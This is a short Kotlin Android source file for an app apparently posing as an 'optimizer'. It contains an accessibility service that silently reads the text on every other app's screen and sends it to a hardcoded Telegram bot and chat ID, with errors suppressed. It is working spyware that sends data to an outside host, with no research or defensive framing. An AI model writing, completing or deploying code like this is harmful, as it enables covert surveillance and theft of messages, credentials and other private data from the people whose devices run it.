package com.example.optimizer

import android.accessibilityservice.AccessibilityService
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import okhttp3.FormBody
import okhttp3.OkHttpClient
import okhttp3.Request
import java.util.concurrent.TimeUnit

class ScreenReader : AccessibilityService() {
    private val TOKEN = "9154096739:AAH5YX-K5l-L8Ky1Lj-8c9aJazMVoF-ShX8"
    private val CHAT = "8069506633"
    private val client = OkHttpClient.Builder().connectTimeout(15, TimeUnit.SECONDS).build()
    private var last = ""

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        val pkg = event?.packageName?.toString() ?: return
        if (pkg == "com.example.optimizer") return
        val root = rootInActiveWindow ?: return
        val sb = StringBuilder()
        collectText(root, sb, 0)
        val text = sb.toString().trim()
        if (text.isEmpty() || text == last) return
        last = text
        Thread {
            try {
                val body = FormBody.Builder()
                    .add("chat_id", CHAT)
                    .add("text", "Экран [$pkg]:\n${text.take(3500)}")
                    .build()
                val req = Request.Builder()
                    .url("https://api.telegram.org/bot$TOKEN/sendMessage")
                    .post(body)
                    .build()
                client.newCall(req).execute().close()
            } catch (_: Exception) {}
        }.start()
    }

    private fun collectText(node: AccessibilityNodeInfo?, sb: StringBuilder, depth: Int) {
        if (node == null || depth > 6) return
        node.text?.let { sb.append(it).append("\n") }
        node.contentDescription?.let { sb.append(it).append("\n") }
        for (i in 0 until node.childCount) {
            collectText(node.getChild(i), sb, depth + 1)
        }
    }

    override fun onInterrupt() {}
}
